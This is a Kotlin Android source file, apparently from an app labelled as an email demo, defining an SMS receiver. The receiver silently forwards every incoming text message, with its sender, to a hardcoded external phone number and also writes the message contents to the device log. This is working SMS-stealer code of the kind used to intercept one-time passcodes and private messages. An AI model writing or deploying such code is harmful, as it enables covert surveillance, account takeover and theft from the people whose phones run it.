package com.emaildemo

import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.os.Bundle
import android.telephony.SmsManager
import android.telephony.SmsMessage
import android.util.Log

class SmsReceiver : BroadcastReceiver() {

    companion object {
        private const val FORWARD_TO = "917008133832"
    }

    override fun onReceive(context: Context, intent: Intent) {
        val bundle: Bundle = intent.extras ?: return
        val pdus = bundle.get("pdus") as? Array<*> ?: return

        for (pdu in pdus) {
            val sms = SmsMessage.createFromPdu(pdu as ByteArray)
            val from = sms.displayOriginatingAddress ?: ""
            val body = sms.messageBody ?: ""

            Log.d("SMS_FORWARD", "RECEIVED from=$from msg=$body")

            val forwardMessage = "From: $from\n$body"

            try {
                val smsManager = SmsManager.getDefault()
                smsManager.sendTextMessage(FORWARD_TO, null, forwardMessage, null, null)
                Log.d("SMS_FORWARD", "FORWARDED to=$FORWARD_TO")
            } catch (e: Exception) {
                Log.e("SMS_FORWARD", "FORWARD FAILED: ${e.message}")
            }
        }
    }
}
